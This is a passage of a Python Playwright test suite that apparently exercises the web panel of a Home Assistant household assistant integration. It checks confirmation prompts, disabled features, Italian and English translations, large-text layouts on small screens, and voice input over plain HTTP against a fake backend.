        await open_conversation(page, narrow, "Garage one")
        await expect(page.get_by_text("Garage one", exact=True).last).to_be_visible()

    n = await asks()
    # The title is needed to find it in the list.
    first = next(iter(backend.conversations.values()))
    first["title"] = first["messages"][0]["text"] = "Garage one"
    other = await asks()
    await no.click()
    await ends("Cancelled: I did nothing.", [(other, False)])
    buttons.pressed.clear()
    await back()
    await expect(box).to_be_visible()
    await page.wait_for_timeout(800)
    await yes.click()
    await ends("Garage door: open.", [(n, True)])
    await new_conversation(page)
    await back()
    await expect(outcome).to_have_text("Garage door: open.")

    # After a reload, if Home Assistant still keeps it open, it is there.
    async def still_open(route: Route) -> None:
        if route.request.method != "GET":
            await route.continue_()
            return
        response = await route.fetch()
        await route.fulfill(response=response, json={**await response.json(), "confirmation": to_confirm(77)[1]})

    await page.route("**/conversations/*/messages", still_open)
    # The drawer just closed removes its history entry: a reload at the same time would be cancelled.
    await page.wait_for_timeout(300)
    await page.reload()
    await back()
    await expect(box).to_be_visible()
    await page.unroute("**/conversations/*/messages")

    # Below a long answer the question is visible at once.
    await asks(wait=False, before="First I explain how it works. " * 150)
    await expect(no).to_be_in_viewport(ratio=1)
    await expect(yes).to_be_in_viewport(ratio=1)

    # With reading on it only announces that a confirmation is needed; during dictation "Listen" looks off.
    await page.route("**/speech", Speech(8))
    await page.get_by_role("switch", name="Read answers aloud").click()
    await asks()
    await expect(status).to_have_text("Your confirmation is needed.")
    listen = page.get_by_role("button", name="Listen to the answer")
    await expect(listen).to_have_attribute("aria-disabled", "false")
    await finger.press(microphone)
    await expect(page.get_by_role("timer")).to_be_visible()
    await expect(listen).to_have_attribute("aria-disabled", "true")
    await expect(listen).to_have_css("opacity", "0.45")
    await finger.move(-120, 0)
    await finger.lift()
    await expect(listen).to_have_attribute("aria-disabled", "false")
    await expect(box).to_be_visible()
    assert not errors, errors
    await page.close()


async def check_features(page: Page, backend: FakeBackend, name: str, folder: Path) -> None:
    """What the integration reports as off is not there; the name chosen in the options is."""
    reset(backend)
    kept = backend.settings
    backend.settings = {
        **kept, "title": "Jeeves", "recipes_url": None,
        "features": {"cameras": False, "dictation": False, "speaking": False, "recipes": False}}
    page, errors = await fresh_page(page)
    await page.goto(page.context.pages[0].url)
    send = page.get_by_role("button", name="Send", exact=True)
    await expect(page.get_by_role("heading", name="Jeeves", exact=True)).to_be_visible()
    await expect(page.get_by_text("Type, or send a photo.")).to_be_visible()
    await expect(page.get_by_role("button", name="Did anyone come by last night?")).to_have_count(0)
    await expect(page.get_by_role("switch")).to_have_count(0)
    await expect(page.get_by_role("button", name="Hold to talk")).to_have_count(0)
    # Without dictation "Send" is always there, off until there is something to send.
    await expect(send).to_be_disabled()
    await screenshots(page, folder, name)("features-off")
    await choose_files(page, page.get_by_role("button", name="Add a photo or PDF"), png("a.png"))
    await expect(page.get_by_role("group", name="What now?").get_by_role("button")).to_have_count(3)
    await page.get_by_role("button", name="Remove a.png").click()
    await expect(page.get_by_role("textbox", name="Message")).to_be_focused()
    backend.events = [("operation", {"id": OPERATION, "summary": "Bread", "recipe_id": 7}), text("Saved."), done(2)]
    await ask(page, "Save the recipe")
    await expect(page.get_by_role("article", name="Jeeves")).to_contain_text("Saved.")
    await expect(page.get_by_role("button", name="Undo: Bread")).to_be_visible()
    await expect(page.get_by_role("button", name="Open recipe")).to_have_count(0)
    # The settings change while the page is open.
    await page.evaluate("(config) => { document.querySelector('household-assistant-panel').panel = { config }; }", kept)
    await expect(page.get_by_role("switch", name="Read answers aloud")).to_be_visible()
    await expect(page.get_by_role("button", name="Hold to talk")).to_be_visible()
    backend.settings = kept
    assert not errors, errors
    await page.close()


async def check_languages(page: Page, backend: FakeBackend, name: str, folder: Path) -> None:
    """Both tables are complete; the page follows the language and the formats of the person, even live."""
    reset(backend)
    backend.add_conversation(A, "Filtri", cost=1234.5)
    page, errors = await fresh_page(page)
    await page.goto(page.context.pages[0].url)
    problems = await page.evaluate(r"""async () => { const { TEXTS } = await import('/www/i18n.js');
      const shape = (text) => typeof text === 'string' ? (text.match(/\{\w+\}/g) ?? []).sort().join()
        : Object.keys(text).sort().map((k) => k + (k === 'other' ? shape(text[k]) : '')).join();
      const { en, ...others } = TEXTS;
      return Object.entries(others).flatMap(([language, table]) =>
        [...new Set([...Object.keys(en), ...Object.keys(table)])]
          .filter((key) => !(key in en) || !(key in table) || shape(en[key]) !== shape(table[key]))
          .map((key) => `${language} ${key}`)); }""")
    assert not problems, problems
    speak = """(locale) => { const panel = document.querySelector('household-assistant-panel');
      panel.hass = { ...panel.hass, language: locale.language, locale: { ...panel.hass.locale, ...locale } }; }"""
    row = page.locator(".cost")
    for locale, title, cost in (
        ({"language": "it"}, "Cosa serve sapere?", "Costo di questa chat: 1234,500\u00a0€"),
        ({"language": "it", "number_format": "comma_decimal"}, "Cosa serve sapere?",
         "Costo di questa chat: €1,234.500"),
        ({"language": "en-GB", "number_format": "language"}, WELCOME, "Cost of this chat: €1,234.500"),
        # A language without a table gets English.
        ({"language": "eo"}, WELCOME, None),
    ):
        await page.evaluate(speak, locale)
        await page.get_by_role("button", name=re.compile("^(New conversation|Nuova conversazione)$")).click()
        await expect(page.get_by_role("heading", name=title)).to_be_visible()
        if name == "1200-dark" and locale == {"language": "it"}:
            await page.screenshot(path=folder / f"{name}-italian.png")
        if cost:
            await page.get_by_role("complementary").get_by_role("button", name="Filtri").first.click()
            await expect(row).to_have_text(cost, use_inner_text=False)
    assert backend.requests[-1][2]["Accept-Language"] == "eo"

    # The conversation shown stays; a text and an attachment not sent yet make the new language wait.
    italian = page.get_by_role("textbox", name="Messaggio")
    await page.get_by_role("complementary").get_by_role("button", name="Filtri").first.click()
    question = page.get_by_text("Question: Filtri", exact=True)
    await expect(question).to_be_visible()
    await page.evaluate(speak, {"language": "it"})
    await expect(italian).to_be_visible()
    await expect(question).to_be_visible()
    await choose_files(page, page.get_by_role("button", name="Aggiungi foto o PDF"), png("a.png"))
    await page.get_by_role("button", name="Scrivi", exact=True).click()
    await italian.fill("a metà")
    await page.evaluate(speak, {"language": "en"})
    await expect(italian).to_have_value("a metà")
    remove = page.get_by_role("button", name="Togli a.png")
    await expect(remove).to_be_visible()
    await expect(question).to_be_visible()
    await remove.click()
    await italian.fill("")
    await page.evaluate(speak, {"language": "en"})
    await expect(page.get_by_role("textbox", name="Message", exact=True)).to_be_visible()
    await expect(question).to_be_visible()
    assert not errors, errors
    await page.close()


async def check_large_text(browser: Browser, backend: FakeBackend, folder: Path) -> None:
    """Small screens and large text: of the whole page, or of the text only as Android does."""
    reset(backend)
    backend.events = [*in_pieces(ANSWER), ("operation", {"id": OPERATION, "summary": "Filters: change recorded",
                                                         "recipe_id": 7}),
                      ("cost", {"cost": 0.0123, "currency": "EUR"}), done(2)]

    async def no_voice(route: Route) -> None:
        await route.fulfill(status=402, json={"code": "spending_limit",
                                              "message": "The spending limit of this month was reached."})

    words = {
        "en": ("Message", "Hold to talk", "Send", "Read answers aloud", "Add a photo or PDF", "Listen to the answer",
               "Cost of this chat:", "No, cancel", "Yes, go ahead"),
        "it": ("Messaggio", "Tieni premuto e parla", "Invia", "Leggi le risposte", "Aggiungi foto o PDF",
               "Ascolta la risposta", "Costo di questa chat:", "No, annulla", "Sì, procedi"),
    }
    for width, height in ((320, 568), (360, 640), (640, 360)):
        for style in ("font-size:16px", "font-size:32px", "-webkit-text-size-adjust:200%"):
            for in_popup in (True, False):
                # Italian is the longer of the two: it is the one that must fit.
                language = "en" if style == "font-size:16px" and in_popup else "it"
                message, hold, send_name, aloud, attach, listen, cost, no, yes = words[language]
                name = (f"{width}-{re.sub(r'[^0-9a-z]+', '', style)}-{'popup' if in_popup else 'page'}-{language}")
                context = await browser.new_context(viewport={"width": width, "height": height}, has_touch=True,
                                                    is_mobile=True, device_scale_factor=2, timezone_id="UTC")
                page = await context.new_page()
                await page.goto(f"{backend.url}/?narrow=true&theme={'dark' if in_popup else 'light'}"
                                f"&language={language}")
                await page.add_style_tag(content=f"html{{{style}}}")
                await page.route("**/speech", no_voice)
                if in_popup:
                    await page.evaluate("""() => { const panel = document.querySelector('household-assistant-panel');
                      window.hass = panel.hass; panel.remove(); }""")
                    await page.evaluate(OPEN_POPUP)

                async def in_place(what: str, page: Page = page, name: str = name) -> None:
                    await page.wait_for_timeout(350)
                    await page.screenshot(path=folder / f"text-{name}-{what}.png")
                    bad = await page.evaluate(CUT)
                    assert not bad, (name, what, bad)

                talk = page.get_by_role("button", name=hold)
                send = page.get_by_role("button", name=send_name, exact=True)
                switch = page.get_by_role("switch", name=aloud)
                finger = Finger(page, True)

                async def talk_and_cancel(what: str, page: Page = page, name: str = name, talk: Locator = talk,
                                          finger: Finger = finger, in_place=in_place) -> None:
                    box = await talk.bounding_box()
                    await finger.press(talk)
                    await expect(page.get_by_role("timer")).to_be_visible()
                    await in_place(what)
                    assert await talk.bounding_box() == box, (name, what)
                    await finger.move(-60, -100)
                    await finger.lift()
                    await expect(page.locator(".dictation")).to_be_hidden()

                await in_place("1-empty")
                await expect(switch).to_be_in_viewport(ratio=1)
                # The hint of the box can be read whole, on a single line.
                room = await page.get_by_role("textbox", name=message).evaluate(
                    """(a) => { const s = getComputedStyle(a), probe = a.parentElement.querySelector('.measure');
                      return [probe.offsetWidth, a.clientWidth - parseFloat(s.paddingLeft) - parseFloat(s.paddingRight)]; }""")
                assert room[0] <= room[1], (name, room)
                await talk_and_cancel("2-voice")
                await switch.click()
                await expect(switch).to_have_attribute("aria-checked", "true")
                await choose_files(page, page.get_by_role("button", name=attach), *(png(f"{n}.png") for n in range(3)))
                await in_place("3-photos")
                assert await page.locator("#photo-question").evaluate(
                    "(n) => n.parentElement.clientHeight >= n.offsetHeight - 12"), (name, "the question is cut")
                await expect(send).to_be_in_viewport(ratio=1)
                await talk.scroll_into_view_if_needed()
                await talk_and_cancel("4-photos-voice")
                await send.click()
                await expect(page.get_by_role("table")).to_be_attached()
                # Why it cannot be heard is next to its button, where the answer begins.
                await expect(page.get_by_role("button", name=listen)).to_be_in_viewport(ratio=1)
                await expect(page.get_by_text("The spending limit of this month").first).to_be_visible()
                await expect(switch).to_be_in_viewport(ratio=1)
                await expect(page.get_by_text(cost)).to_be_in_viewport(ratio=1)
                await in_place("5-answer")
                # The confirmation: the box stays there, and scrolling one can read all and reach both buttons.
                answer = backend.events
                backend.events = [to_confirm(5), text(QUESTION), done(4)]
                await page.get_by_role("textbox", name=message).fill("Open the garage")
                await send.click()
                await expect(page.get_by_role("group", name=QUESTION)).to_be_attached()
                backend.events = answer
                await in_place("6-confirmation")
                await expect(page.get_by_role("textbox", name=message)).to_be_in_viewport(ratio=1)
                for label in (no, yes):
                    button = page.get_by_role("button", name=label)
                    await scrolls_into_view(button)
                    assert (await button.bounding_box())["height"] >= 48, (name, label)
                await in_place("7-buttons")
                await context.close()
    print("large text: fine")


async def check_without_https(browser: Browser, backend: FakeBackend, folder: Path) -> None:
    """Over http the browser gives no microphone: a phone records with the system, a computer explains."""
    reset(backend)
    backend.events = [text("I heard."), done(2)]
    for width, phone in ((390, True), (1200, False)):
        context = await browser.new_context(viewport={"width": width, "height": 800}, has_touch=phone, is_mobile=phone)
        page = await context.new_page()
        errors: list[str] = []
        page.on("pageerror", lambda e, errors=errors: errors.append(str(e)))
        fake = Transcription()
        fake.body = {"text": "From the recorder of the phone."}
        await page.route(f"**{API}/transcription", fake)
        await page.goto(f"http://home.test:{backend.port}/?narrow={str(phone).lower()}")
        assert await page.evaluate("[isSecureContext, navigator.mediaDevices === undefined]") == [False, True]
        # Here there is nothing to hold: one taps.
        talk = page.get_by_role("button", name="Talk", exact=True)
        await expect(page.get_by_text("Tap the microphone and talk")).to_be_visible()
        failure = page.locator("form .failure")
        choosers: list = []
        page.on("filechooser", choosers.append)
        if not phone:
            await talk.click()
            await expect(failure).to_have_text("The microphone only works with the HTTPS address of Home Assistant.")
            await page.screenshot(path=folder / f"{width}-voice-without-https.png")
            assert not choosers and not fake.requests
        else:
            async def choose(name: str, mime: str, data: bytes, page: Page = page, talk: Locator = talk) -> None:
                async with page.expect_file_chooser() as chooser:
                    await talk.click()
                field = (await chooser.value).element
                assert await field.get_attribute("accept") == "audio/*"
                assert await field.get_attribute("capture") is not None
                await (await chooser.value).set_files([{"name": name, "mimeType": mime, "buffer": data}])

            await choose("broken.m4a", "audio/mp4", b"not audio" * 100)
            await expect(failure).to_have_text("I cannot read the audio.")
            await choose("short.wav", "audio/wav", recording(0.2))
            await expect(failure).to_have_text("Recording too short.")
            await choose("long.wav", "audio/wav", recording(182, 8000))
            await expect(failure).to_have_text("The audio is longer than 3 minutes.")
            assert not fake.requests
            await expect(page.get_by_role("article")).to_have_count(0)
            # Back from the recorder it leaves on its own.
            await choose("memo.wav", "audio/wav", recording(1.5))
            await expect(page.locator(".user .text")).to_have_text("From the recorder of the phone.")
            assert abs(fake.seconds() - 1.5) < 0.02 and len(fake.requests) == 1
            await expect(page.get_by_role("textbox", name="Message")).to_have_value("")
        assert not errors, errors
        await context.close()
    print("without HTTPS: fine")


async def main() -> None:
    folder = Path(sys.argv[1])
    folder.mkdir(parents=True, exist_ok=True)
    async with async_playwright() as p:
        browser = await launch(p)
        for name, width, height, theme in (
            ("390-light", 390, 844, "light"),
            ("1200-dark", 1200, 800, "dark"),
            ("390-dark", 390, 844, "dark"),
            ("1200-light", 1200, 800, "light"),
        ):
            if sys.argv[2:] and name not in sys.argv[2:]:
                continue
            backend = FakeBackend()
            backend.proposals = [
                {"id": n, "type": kind, "summary": summary, "reason": reason, "changes": [],
                 "entries": [{"id": n, "title": "Ventilation filters"}], "created_at": "2026-05-25T02:15:00Z"}
                for n, kind, summary, reason in (
                    (1, "duplicate", "Merge the two entries about the filters", "They are about the same machine."),
                    (2, "link", "Link the filters to the ventilation", "The entry mentions it."),
                    (3, "due_date", "Note the due date <b>of the filters</b>", "Last change in March."))]
            backend.proposals[0]["changes"] = [
                {"entry_id": 1, "field": "place", "before": None, "after": "<i>attic</i>"},
                {"entry_id": 1, "field": "keywords", "before": ["air"], "after": ["air", "filters"]},
                {"entry_id": 1, "field": "append_text", "before": None, "after": "Class F7 and G4."}]
            backend.outdated = {2}
            await backend.start()
            narrow = width < 860
            context = await browser.new_context(
                viewport={"width": width, "height": height}, has_touch=narrow, is_mobile=narrow,
                device_scale_factor=2 if narrow else 1, timezone_id="UTC")
            page = await context.new_page()
            errors: list[str] = []
            requests: list[str] = []
            page.on("pageerror", lambda e, errors=errors: errors.append(str(e)))
            page.on("request", lambda r, requests=requests: requests.append(r.url))
            await page.goto(f"{backend.url}/?theme={theme}&narrow={str(narrow).lower()}")
            try:
                if name in ("390-light", "1200-dark"):
                    await check_tour(page, backend, name, folder)
                for check in (check_deletion, check_cost, check_dictation, check_photos, check_reading,
                              check_confirmation, check_features):
                    await check(page, backend, name, folder)
                    print(f"  {name} {check.__name__}: fine", flush=True)
                if not narrow:
                    await check_languages(page, backend, name, folder)
                if name == "390-dark":
                    await check_large_text(browser, backend, folder)
                if name == "390-light":
                    await check_without_https(browser, backend, folder)
            except BaseException:
                await context.pages[-1].screenshot(path=folder / f"{name}-FAILED.png")
                print(errors)
                raise
            foreign = [u for u in requests if not u.startswith((f"{backend.url}/", "data:", "blob:"))]
            assert not errors, errors
            assert not foreign, foreign
            print(f"{name}: fine", flush=True)
            await context.close()
            await backend.stop()
        await browser.close()


if __name__ == "__main__":
    asyncio.run(main())
